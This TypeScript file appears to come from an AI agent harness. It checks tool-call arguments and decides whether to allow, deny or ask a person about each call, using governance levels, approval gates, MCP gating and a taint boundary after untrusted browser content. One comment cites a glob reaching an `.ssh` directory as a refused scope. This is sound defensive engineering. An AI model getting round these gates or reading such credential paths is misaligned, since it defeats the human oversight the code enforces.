  const s = (spec ?? {}) as Record<string, unknown>;
  if (Array.isArray(s.enum)) return s.enum.map((v) => JSON.stringify(v)).join(" | ");
  if (s.type === "array") return s.items ? `array of ${typeText(s.items)}` : "array";
  if (s.type === "object" && s.properties && typeof s.properties === "object") {
    const req = new Set(Array.isArray(s.required) ? (s.required as string[]) : []);
    return `{${Object.entries(s.properties as Record<string, unknown>)
      .map(([k, v]) => `${k}${req.has(k) ? "" : "?"}: ${typeText(v)}`)
      .join(", ")}}`;
  }
  return typeof s.type === "string" ? s.type : "any";
}

/**
 * The parameters a built-in tool takes, in one line --
 * `path (string, required), old_text (string, required), …` -- or null for a
 * name with no schema in this build.
 */
export function toolParamsText(name: string, readWindow?: number, editVariant?: EditMode, softShell?: boolean): string | null {
  const params = parametersFor(name, readWindow, editVariant, softShell);
  const props = (params?.properties ?? undefined) as Record<string, unknown> | undefined;
  if (!props) return null;
  const req = new Set(Array.isArray(params!.required) ? (params!.required as string[]) : []);
  const list = Object.entries(props).map(
    ([k, v]) => `${k} (${typeText(v)}${req.has(k) ? ", required" : ""})`
  );
  return list.length > 0 ? list.join(", ") : "no parameters";
}

/** The JSON type of a value, with integers told apart from other numbers. */
function jsonType(v: unknown): string {
  if (v === null) return "null";
  if (Array.isArray(v)) return "array";
  if (typeof v === "number") return Number.isInteger(v) ? "integer" : "number";
  return typeof v;
}

export interface ArgProblems {
  /** Required parameters the call did not send. */
  missing: string[];
  /** Parameters sent with a value of the wrong JSON type. */
  wrongType: Array<{ key: string; want: string; got: string }>;
  /** Keys the call sent that the tool does not take. */
  unknown: string[];
}

/**
 * Where a call's arguments disagree with a built-in tool's schema, top-level
 * keys only. Null when the tool has no schema in this build. The parser's own
 * markers (`__gnomon_args_*`) are not the model's keys and are skipped.
 */
export function argProblems(
  name: string,
  args: Record<string, unknown>,
  readWindow?: number,
  editVariant?: EditMode,
  softShell?: boolean
): ArgProblems | null {
  const params = parametersFor(name, readWindow, editVariant, softShell);
  const props = (params?.properties ?? undefined) as Record<string, Record<string, unknown>> | undefined;
  if (!props) return null;
  const required = Array.isArray(params!.required) ? (params!.required as string[]) : [];
  const missing = required.filter((k) => args[k] === undefined);
  const wrongType: ArgProblems["wrongType"] = [];
  const unknown: string[] = [];
  for (const [k, v] of Object.entries(args)) {
    if (k.startsWith("__gnomon_")) continue;
    const spec = props[k];
    if (!spec) {
      unknown.push(k);
      continue;
    }
    const want = typeof spec.type === "string" ? spec.type : undefined;
    if (!want || v === undefined) continue;
    const got = jsonType(v);
    if (got !== want && !(want === "number" && got === "integer")) wrongType.push({ key: k, want, got });
  }
  return { missing, wrongType, unknown };
}

const ticked = (keys: string[]) => keys.map((k) => `\`${k}\``).join(", ");

/**
 * The paragraph appended to a failed call whose arguments do not match the
 * schema, or "" when they do (or the tool has none). Unknown keys alone do not
 * trigger it -- every tool ignores an extra key, so a call that failed with one
 * failed for another reason -- but they are named when it fires, because a
 * misnamed key is the usual reason a required one is missing.
 */
export function schemaRepairText(
  name: string,
  args: Record<string, unknown>,
  readWindow?: number,
  editVariant?: EditMode,
  softShell?: boolean
): string {
  const p = argProblems(name, args, readWindow, editVariant, softShell);
  if (!p || (p.missing.length === 0 && p.wrongType.length === 0)) return "";
  const parts: string[] = [];
  if (p.missing.length > 0) parts.push(`missing ${ticked(p.missing)}`);
  for (const w of p.wrongType) parts.push(`\`${w.key}\` must be ${w.want}, not ${w.got}`);
  if (p.unknown.length > 0) {
    parts.push(
      `${ticked(p.unknown)} ${p.unknown.length === 1 ? "is not a parameter" : "are not parameters"} of ${name}`
    );
  }
  return (
    `\n\nYour ${name} call does not match its parameters: ${parts.join("; ")}. ` +
    `${name} takes one JSON object: ${toolParamsText(name, readWindow, editVariant, softShell)}.`
  );
}

/**
 * A failed outcome with the schema's repair text appended, when the call's
 * arguments are why it failed. A success, or a failure whose arguments match
 * the schema, is returned as it was -- the same object.
 */
function withSchemaRepair(
  name: string,
  args: Record<string, unknown>,
  outcome: ToolOutcome,
  readWindow?: number,
  editVariant?: EditMode,
  softShell?: boolean
): ToolOutcome {
  if (outcome.code === TOOL_OK || outcome.code === TOOL_OK_EMPTY) return outcome;
  const text = schemaRepairText(name, args, readWindow, editVariant, softShell);
  return text ? { ...outcome, content: outcome.content + text } : outcome;
}

// ---------------------------------------------------------------------------
// The decision alone
// ---------------------------------------------------------------------------



/** The tools whose calls `toolCallPolicy` decides. Everything else has no pre-execution rule. */
export const POLICY_TOOLS = ["bash", "write", "edit", "read", "webfetch"] as const;
export type PolicyTool = (typeof POLICY_TOOLS)[number];

/**
 * The tools toolCallPolicy decides: the POLICY_TOOLS, and `grep` and `glob`,
 * which read what they search and are decided by searchPrecheck (levelled in
 * family `secrets` since shared-governance PR 3; before it they were pinned at
 * prevent).
 */
const DECIDED_TOOLS: ReadonlySet<string> = new Set([...POLICY_TOOLS, "grep", "glob"]);

export interface PolicyDecision {
  decision: "allow" | "deny" | "ask";
  /** The rule that refused, "approval" for the gate, null when nothing stopped the call. */
  rule: PolicyRule | "approval" | null;
  /** In words, for whoever is told: the model on deny, the person on ask. */
  reason: string;
  /** The bash_allow / bash_deny pattern, when one decided. */
  pattern?: string;
  /** The tool outcome code the loop would have returned, on deny. */
  code?: number;
  /**
   * Present only when `[governance]` (or a role's `governance`) is declared
   * (CONTRACTS.md §36). `verdict` is what the rules said; `decision` above is
   * what the caller must do once the level is applied. `family` and `level`
   * are those of `rule` (null: a structural rule, or an unlevelled read ask).
   */
  verdict?: "allow" | "deny" | "ask";
  family?: GovernanceFamily | null;
  level?: GovernanceLevel | null;
  /** Verdicts recorded and not applied, because their family sits below prevent, in the order they were found. */
  levelled?: LevelledHit[];
  /**
   * Present only when `[approval] readonly_bash = "allow"` is why the gate did
   * not ask: a bash call under on_write read as read-only (readonly_bash.ts).
   */
  exempt?: "readonly_bash";
}

/**
 * What this loop would do with a tool call, decided without doing it.
 *
 * Every answer comes from the code the tool itself runs first -- the role's
 * tool list, then the tool's precheck (bashPrecheck, writePrecheck,
 * readPrecheck, webfetchPrecheck), then needsApproval under ctx.gate. So
 * `gnomon guard` and the loop cannot disagree about a call: there is one copy
 * of each rule, and both callers reach it.
 *
 *   deny   the loop refuses it (a refusal code, 2-4) and never asks
 *   ask    the loop would ask the person before running it
 *   allow  the loop would run it without asking. Including a call the tool
 *          would then fail on its own (an empty command): failing is not
 *          refusing, and the reason says so.
 *
 * Only the POLICY_TOOLS, grep and glob are decided; anything else is an error
 * to the caller, never a silent allow. A grep or glob is decided as another
 * harness would run it (searchPrecheck `host`).
 */
export async function toolCallPolicy(
  name: string,
  args: Record<string, unknown>,
  ctx: ToolContext,
  offered: Set<string>
): Promise<PolicyDecision> {
  // No [governance] declared: the decision as it always was, byte for byte.
  if (!ctx.governance) return rulesDecide(name, args, ctx, offered);
  const ev: ToolContext = { ...ctx, levelled: [] };
  const said = await rulesDecide(name, args, ev, offered);
  return applyLevels(name, said, ev.levelled!, ctx.governance);
}

/**
 * The level applied to what the rules said, in the one place it is applied.
 *
 * A deny the precheck still returned is from a family at prevent or above, or
 * structural: it stands. An ask (`[approval] gate`, `repo_code`) takes the
 * level of the calling tool's family (ruleFamily "by_tool"): below prevent
 * it is recorded and the call is allowed. A call with any verdict recorded
 * and nothing applied is `allow`, and names the first recorded rule.
 */
function applyLevels(
  name: string,
  said: PolicyDecision,
  hits: LevelledHit[],
  governance: GovernanceLevels
): PolicyDecision {
  const familyOf = (rule: PolicyDecision["rule"]) => (rule ? ruleFamily(rule, name) : null);
  if (said.decision === "ask" && said.rule) {
    const family = familyOf(said.rule);
    const level = family ? governance.levels[family] : null;
    if (family && level && !levelAtLeast(level, "prevent")) {
      hits.push({ rule: said.rule, family, level, verdict: "ask", reason: said.reason });
      said = { decision: "allow", rule: null, reason: said.reason };
    }
  }
  const verdict: PolicyDecision["decision"] = [said.decision, ...hits.map((h) => h.verdict)].reduce((a, b) =>
    a === "deny" || b === "deny" ? "deny" : a === "ask" || b === "ask" ? "ask" : "allow"
  );
  const extra = hits.length > 0 ? { levelled: hits } : {};
  if (said.decision !== "allow" || hits.length === 0) {
    // The operator's explicit per-task ceiling is structural, regardless of the role level.
    const family = said.rule === "write_allow" && said.pattern === "run:write_allow" ? null : familyOf(said.rule);
    return { ...said, verdict, family, level: family ? governance.levels[family] : null, ...extra };
  }
  const first = hits[0]!;
  return {
    decision: "allow",
    rule: first.rule,
    reason: `[governance] ${first.family} = "${first.level}": recorded, not applied. ${first.reason}`,
    ...(first.pattern ? { pattern: first.pattern } : {}),
    verdict,
    family: first.family,
    level: first.level,
    ...(said.exempt ? { exempt: said.exempt } : {}),
    ...extra,
  };
}

/** The rules alone, before any level: what toolCallPolicy always answered. */
async function rulesDecide(
  name: string,
  args: Record<string, unknown>,
  ctx: ToolContext,
  offered: Set<string>
): Promise<PolicyDecision> {
  const deny = (r: Precheck): PolicyDecision => ({
    decision: "deny",
    rule: r.rule ?? null,
    reason: r.content,
    code: r.code,
    ...(r.pattern ? { pattern: r.pattern } : {}),
  });
  if (!offered.has(name)) return deny(notOffered(name, offered));
  let pre: Precheck | null;
  switch (name) {
    case "bash":
      pre = bashPrecheck(args, ctx);
      break;
    case "write":
    case "edit": {
      const w = writePrecheck(name, args, ctx);
      pre = "refusal" in w ? w.refusal : null;
      break;
    }
    case "read": {
      const r = readPrecheck(args, ctx);
      pre = "refusal" in r ? r.refusal : null;
      break;
    }
    case "webfetch": {
      const f = await webfetchPrecheck(args, ctx);
      pre = "refusal" in f ? f.refusal : null;
      break;
    }
    case "grep":
    case "glob":
      pre = searchPrecheck(name, args, ctx, true);
      break;
    default:
      throw new Error(`no pre-execution policy for "${name}" (decided: ${POLICY_TOOLS.join(", ")})`);
  }
  if (pre?.rule) return deny(pre);
  if (pre) {
    return { decision: "allow", rule: null, reason: `no rule refuses it; the call itself would fail: ${pre.summary}` };
  }
  // A call that runs repository-defined code says so to whoever is asked, and
  // under `[approval] repo_code = true` it is asked whatever the gate says.
  const runs = name === "bash" && typeof args.command === "string" ? repoCodeRuns(args.command) : [];
  const note = runs.length > 0 ? ` It ${repoCodeNote(runs, ctx.root).join("; ").trim()}.` : "";
  if (runs.length > 0 && repoCodeAsks(ctx)) {
    return {
      decision: "ask",
      rule: "repo_code",
      reason: `[approval] repo_code = true asks a person before a call that runs code the repository defines.${note}`,
    };
  }
  // `[approval] readonly_bash = "allow"`: a read-only bash call is not one the
  // on_write gate asks about. Every rule above has already had its say.
  const readonly = readonlyBashExempt(name, args, ctx);
  if (readonly) {
    return { decision: "allow", rule: null, reason: readonlyBashReason(readonly), exempt: "readonly_bash" };
  }
  if (needsApproval(name, ctx.gate)) {
    return {
      decision: "ask",
      rule: "approval",
      reason: `[approval] gate = "${ctx.gate}" asks a person before ${ctx.gate === "always" ? "every" : "every mutating"} call — this is a ${name} call${note ? `.${note}` : ""}`,
    };
  }
  return { decision: "allow", rule: null, reason: `no rule refuses it${note ? `.${note}` : ""}` };
}

export async function executeTool(
  name: string,
  args: Record<string, unknown>,
  ctx: ToolContext,
  offered: Set<string>
): Promise<ToolOutcome> {
  if (!offered.has(name)) {
    const refused = outcomeOf(notOffered(name, offered));
    // Structural, refused at every level; recorded like any other decision.
    return ctx.governance && DECIDED_TOOLS.has(name)
      ? withGovernance(refused, await toolCallPolicy(name, args, ctx, offered))
      : refused;
  }

  if (ctx.writeAllowRun !== undefined && ctx.signal?.aborted) {
    return { code: TOOL_FAILED, summary: `${name} — scoped task stopped`, content: "Scoped invocation was cancelled before this tool could run." };
  }
  if (ctx.writeAllowRun !== undefined && !RUN_SCOPE_TOOLS.has(name)) {
    return outcomeOf(scopedRefusal(name, "This tool cannot enforce the task's write scope."));
  }
  // No job handles from a scoped shell: later asynchronous control could outlive the task.
  if (ctx.writeAllowRun !== undefined && ctx.jobs) ctx = { ...ctx, jobs: undefined };

  // A call the endpoint never finished emitting. Named as such rather than
  // dispatched with the arguments stripped: a truncated `read {"path": "src/ma`
  // used to arrive as `read {}` and come back "read needs a `path`. Nothing was
  // given", which is a true sentence about a false premise -- the model DID
  // give one, and the wire cut it off. Told an argument is missing it invents
  // one; told the call was truncated it re-emits it.
  const truncated = args[ARGS_TRUNCATED];
  if (typeof truncated === "string") {
    const shown = truncated.length > 200 ? `${truncated.slice(0, 200)}…` : truncated;
    return {
      code: TOOL_FAILED,
      content:
        `Your ${name} call did not arrive complete: its arguments were cut off ` +
        `mid-JSON after ${truncated.length} characters, so no argument could be ` +
        `read and NOTHING RAN. This is a transport truncation, not a mistake in ` +
        `what you asked for. Send the same call again, shorter if it was long.\n` +
        `Received: ${shown}`,
      summary: `${name} — arguments truncated in transit (${truncated.length} chars)`,
    };
  }

  // Arguments that arrived whole and could not be read. Refused rather than
  // dispatched: stripped to `{}`, `read {'path': 'a'}` would come back
  // "read needs a `path`", the same true-sentence-false-premise as above. The
  // parse error goes back verbatim because it names the position and the
  // fault, which is the one thing the model needs to write it correctly.
  const malformed = args[ARGS_MALFORMED] as { raw?: unknown; error?: unknown } | undefined;
  if (malformed && typeof malformed === "object") {
    const raw = typeof malformed.raw === "string" ? malformed.raw : JSON.stringify(malformed.raw);
    const shown = raw.length > 200 ? `${raw.slice(0, 200)}…` : raw;
    const error = String(malformed.error ?? "not a JSON object");
    // "Whose keys are this tool's parameters" told the model there was a list
    // without giving it. Named here, so the corrected call can use them.
    const params = toolParamsText(name, ctx.maxLines?.read, ctx.editVariant, ctx.jobs !== undefined && offered.has(JOB_TOOL));
    return {
      code: TOOL_DENIED,
      content:
        `Your ${name} call's arguments could not be read (${error}), so NOTHING ` +
        `RAN. Arguments must be ONE JSON object whose keys are this tool's ` +
        `parameters: double-quoted keys and strings, newlines inside strings ` +
        `escaped as \\n. Re-issue the ${name} call with corrected arguments.\n` +
        (params ? `${name} takes: ${params}.\n` : "") +
        `Received: ${shown}`,
      summary: `${name} — malformed arguments (${error.slice(0, 80)})`,
    };
  }

  // `[governance]` levels (governance.ts): the decision comes from
  // toolCallPolicy, the function `gnomon guard` calls, and the tool then runs
  // with the same levelling, so its own precheck skips exactly the verdicts
  // the decision recorded. Absent a declaration, none of this runs.
  let levels: PolicyDecision | undefined;
  let runCtx = ctx;
  if (ctx.governance && DECIDED_TOOLS.has(name)) {
    levels = await toolCallPolicy(name, args, ctx, offered);
    const askLevelled = levels.levelled?.some((h) => h.verdict === "ask") ?? false;
    runCtx = { ...ctx, levelled: [], ...(askLevelled ? { gate: "never" as ApprovalGate, levelledAsk: true } : {}) };
  }

  // A throw here would take the whole session down: an unguarded
  // readFileSync on a directory (EISDIR) once killed a live run outright.
  // A broken tool is an apparatus_failure the model can be told about.
  let outcome: ToolOutcome;
  try {
    // A command runs as a job only where the caller offered `job` to wait on
    // it: the model's own calls. The declared [verify] check, the bootstrap
    // and the must-fail-first re-run offer bash alone, and are killed at the
    // timeout as they always were.
    // A search decided as another harness runs it may be refused for a scope
    // gnomon's own walk would not reach (a glob pattern naming `/home/u/.ssh`):
    // refused here as the guard refuses it, not walked.
    outcome =
      levels?.decision === "deny" && (name === "grep" || name === "glob")
        ? { code: levels.code ?? TOOL_DENIED, content: levels.reason, summary: `${name} — refused (${levels.rule})` }
        : await dispatch(name, args, runCtx.jobs && !offered.has(JOB_TOOL) ? { ...runCtx, jobs: undefined } : runCtx);
  } catch (err) {
    const msg = err instanceof Error ? err.message : String(err);
    outcome = {
      code: TOOL_FAILED,
      content: `Tool "${name}" failed: ${msg}`,
      summary: `${name} — ${msg}`,
    };
  }
  if (levels) outcome = withGovernance(outcome, levels);
  // Error path only: a call that failed with arguments the schema does not
  // accept is told which parameters the tool takes. Anything else is returned
  // untouched.
  return withSchemaRepair(name, args, outcome, ctx.maxLines?.read, ctx.editVariant, ctx.jobs !== undefined && offered.has(JOB_TOOL));
}

/**
 * The governance record on an outcome, and at advise the warning appended to
 * what the model reads: what prevent would have done, and why.
 */
function withGovernance(outcome: ToolOutcome, p: PolicyDecision): ToolOutcome {
  // Advice is for a call that goes ahead; one still refused is told why it was refused, and no more.
  const advised = p.decision === "deny" ? [] : (p.levelled ?? []).filter((h) => h.level === "advise");
  const governance: ToolGovernance = {
    verdict: p.verdict ?? p.decision,
    decision: p.decision,
    rule: p.rule,
    family: p.family ?? null,
    level: p.level ?? null,
    ...(p.levelled ? { levelled: p.levelled.map(({ rule, family, level, verdict }) => ({ rule, family, level, verdict })) } : {}),
    ...(advised.length > 0 ? { advised: true } : {}),
  };
  return {
    ...outcome,
    ...(advised.length > 0 ? { content: `${outcome.content}\n\n${adviseText(advised)}` } : {}),
    governance,
  };
}

async function dispatch(
  name: string,
  args: Record<string, unknown>,
  ctx: ToolContext
): Promise<ToolOutcome> {
  // CaMeL-style taint boundary: after ingesting untrusted browser content under
  // taint_isolation = "strict", privileged mutations cannot run unattended under gate = "never".
  if (
    ctx.taintState?.tainted &&
    ctx.browserPolicy?.taintIsolation === "strict" &&
    ctx.gate === "never" &&
    (name === "bash" || name === "write" || name === "edit")
  ) {
    const ok = await ctx.approve({
      tool: name,
      summary: `${name} — tainted turn boundary`,
      preview: [
        `This turn ingested untrusted browser content from ${ctx.taintState.sources.join(", ")}. Confirm privileged ${name} call.`,
      ],
    });
    if (!ok) {
      return {
        code: TOOL_DENIED,
        content:
          `Refused (browser:taint_boundary): turn read untrusted browser data under ` +
          `taint_isolation = "strict" and privileged action "${name}" was not approved. ` +
          `Isolate browsing in a read-only role such as browser_scout.`,
        summary: `${name} — refused (taint boundary)`,
      };
    }
  }

  // MCP tools are named `mcp__<server>__<tool>` and routed to their server.
  if (name.startsWith("mcp__")) {
    if (!ctx.mcp) {
      return {
        code: TOOL_NOT_DECLARED,
        content: `Refused: "${name}" is an MCP tool, but no MCP server is connected.`,
        summary: `${name} — no mcp`,
      };
    }
    const serverMatch = /^mcp__([^_](?:.*?)?)__(.+)$/.exec(name);
    const serverName = serverMatch ? serverMatch[1]! : "";
    const serverDef = ctx.mcpServerDefs?.[serverName];
    const classified = classifyMcpTarget(name, args, serverDef, {
      browserDeclared: ctx.browserPolicy !== undefined,
      computerUseDeclared: ctx.computerUsePolicy !== undefined,
    });

    if (classified.kind === "browser") {
      const policy: BrowserPolicy = {
        ...(ctx.browserPolicy ?? { enabled: false }),
        ...(ctx.browserState?.lastObservationHash ? { currentObservationHash: ctx.browserState.lastObservationHash } : {}),
      };
      const verdict = evaluateBrowserCall(
        classified.call,
        policy,
        ctx.surfaceHash ?? "unknown",
        ctx.browserState?.actions ?? 0
      );
      const pv = {
        schema: verdict.schema,
        decision: verdict.decision,
        rule: verdict.rule,
        auditDigest: verdict.auditDigest,
      };
      if (verdict.decision === "deny") {
        return {
          code: TOOL_DENIED,
          content: `Refused (${verdict.rule}): ${verdict.reason}`,
          summary: `${name} — refused (${verdict.rule})`,
          policyVerdict: pv,
        };
      }
      if (verdict.decision === "ask") {
        const ok = await ctx.approve({
          tool: name,
          summary: `${name} — browser ${classified.call.action}`,
          preview: [
            `action: ${classified.call.action}${classified.call.url ? ` · url: ${classified.call.url}` : ""} · rule: ${verdict.rule}`,
            JSON.stringify(args).slice(0, 1800),
          ],
        });
        if (!ok) {
          return {
            code: TOOL_DENIED,
            content: `Refused: the user declined the ${name} call (${verdict.rule}).`,
            summary: `${name} — denied`,
            policyVerdict: { ...pv, decision: "deny" },
          };
        }
      }
      const r = await ctx.mcp.call(name, args);
      if (ctx.browserState) ctx.browserState.actions++;
      const obsHash = computeObservationHash(r.content + (r.images ?? []).map((i) => i.sha256).join(":"));
      let currentOrigin = ctx.browserState?.lastOrigin;
      if (!r.isError) {
        if (classified.call.url) {
          try {
            currentOrigin = new URL(classified.call.url).origin;
          } catch {
            /* ignore unparseable url */
          }
        }
        if (ctx.browserState) {
          if (READ_ONLY_BROWSER_ACTIONS.has(classified.call.action) || classified.call.action === "navigate") {
            ctx.browserState.lastObservationHash = obsHash;
            if (currentOrigin) ctx.browserState.lastOrigin = currentOrigin;
          } else if (r.images && r.images.length > 0) {
            ctx.browserState.lastObservationHash = obsHash;
          } else {
            ctx.browserState.lastObservationHash = undefined;
          }
        }
      }
      if (ctx.taintState) {
        ctx.taintState.tainted = true;
        if (!ctx.taintState.sources.includes(name)) ctx.taintState.sources.push(name);
        if (currentOrigin && !ctx.taintState.origins.includes(currentOrigin)) ctx.taintState.origins.push(currentOrigin);
      }
      const rawOut =
        (policy.taintIsolation ?? "warn") !== "off"
          ? frameUntrustedBrowserOutput(r.content, {
              tool: name,
              origin: currentOrigin,
              observationHash: obsHash,
            })
          : r.content;
      return {
        code: r.isError ? TOOL_FAILED : TOOL_OK,
        content: clamp(rawOut, ctx, name),
        summary: `${name} — ${r.isError ? "error" : "ok"}`,
        ...(r.images && r.images.length > 0 ? { images: r.images } : {}),
        observationHash: obsHash,
        tainted: { source: name, ...(currentOrigin ? { origin: currentOrigin } : {}) },
        policyVerdict: pv,
      };
    }

    if (classified.kind === "computer_use") {
      const cuPolicy: ComputerUsePolicy = {
        ...(ctx.computerUsePolicy ?? { enabled: false }),
        ...(ctx.browserState?.lastComputerUseObservationHash
          ? { currentObservationHash: ctx.browserState.lastComputerUseObservationHash }
          : {}),
      };
      const verdict = evaluateComputerUseCall(
        classified.call,
        cuPolicy,
        ctx.surfaceHash ?? "unknown",
        ctx.browserState?.computerUseActions ?? 0
      );
      const pv = {
        schema: verdict.schema,
        decision: verdict.decision,
        rule: verdict.rule,
        auditDigest: verdict.auditDigest,
      };
      if (verdict.decision === "deny") {
        return {
          code: TOOL_DENIED,
          content: `Refused (${verdict.rule}): ${verdict.reason}`,
          summary: `${name} — refused (${verdict.rule})`,
          policyVerdict: pv,
        };
      }
      if (verdict.decision === "ask") {
        const ok = await ctx.approve({
          tool: name,
          summary: `${name} — computer_use ${classified.call.action}`,
          preview: [
            `action: ${classified.call.action}${classified.call.targetApp ? ` · app: ${classified.call.targetApp}` : ""} · rule: ${verdict.rule}`,
            JSON.stringify(args).slice(0, 1800),
          ],
        });
        if (!ok) {
          return {
            code: TOOL_DENIED,
            content: `Refused: the user declined the ${name} call (${verdict.rule}).`,
            summary: `${name} — denied`,
            policyVerdict: { ...pv, decision: "deny" },
          };
        }
      }
      const r = await ctx.mcp.call(name, args);
      if (ctx.browserState) ctx.browserState.computerUseActions++;
      const obsHash = computeObservationHash(r.content + (r.images ?? []).map((i) => i.sha256).join(":"));
      if (!r.isError && ctx.browserState) {
        if (classified.call.action === "screenshot" || (r.images && r.images.length > 0)) {
          ctx.browserState.lastComputerUseObservationHash = obsHash;
        } else if (classified.call.action !== "wait") {
          ctx.browserState.lastComputerUseObservationHash = undefined;
        }
      }
      return {
        code: r.isError ? TOOL_FAILED : TOOL_OK,
        content: clamp(r.content, ctx, name),
        summary: `${name} — ${r.isError ? "error" : "ok"}`,
        ...(r.images && r.images.length > 0 ? { images: r.images } : {}),
        observationHash: obsHash,
        policyVerdict: pv,
      };
    }

    // An MCP call reaches an arbitrary third-party server with model-chosen
    // args — the tool class most likely to have external side effects, and the
    // only one that used to run ungated. Gate it like a mutating built-in:
    // prompt under on_write and always, proceed silently only under `never`.
    if (ctx.gate !== "never") {
      const ok = await ctx.approve({
        tool: name,
        summary: `${name} — MCP call`,
        preview: [JSON.stringify(args).slice(0, 2000)],
      });
      if (!ok) {
        return {
          code: TOOL_DENIED,
          content: `Refused: the user declined the ${name} call.`,
          summary: `${name} — denied`,
        };
      }
    }
    const r = await ctx.mcp.call(name, args);
    return {
      code: r.isError ? TOOL_FAILED : TOOL_OK,
      content: clamp(r.content, ctx, name),
      summary: `${name} — ${r.isError ? "error" : "ok"}`,
      ...(r.images && r.images.length > 0 ? { images: r.images } : {}),
    };
  }
  switch (name) {
    case "read":
      return readTool(args, ctx);
    case "bash":
      return withPackageIndex(await bashTool(args, ctx), args, ctx);
    case JOB_TOOL:
      return jobTool(args, ctx);
    case "task":
      return taskTool(args, ctx);
    case "webfetch":
      return webfetchTool(args, ctx);
    case "todo":
      return todoTool(args, ctx);
    case "note":
      return noteTool(args, ctx);
    case "compute":
      return computeTool(args, ctx);
    case "glob":
      return globTool(args, ctx);
    case "grep":
      return grepTool(args, ctx);
    case "write":
      return writeTool(args, ctx);
    case "edit":
      return editTool(args, ctx);
    case "skill":
      return skillTool(args, ctx);
    default:
      return {
        code: TOOL_NOT_DECLARED,
        content: `Refused: "${name}" is declared but not implemented by this build.`,
        summary: `${name} — not implemented`,
      };
  }
}
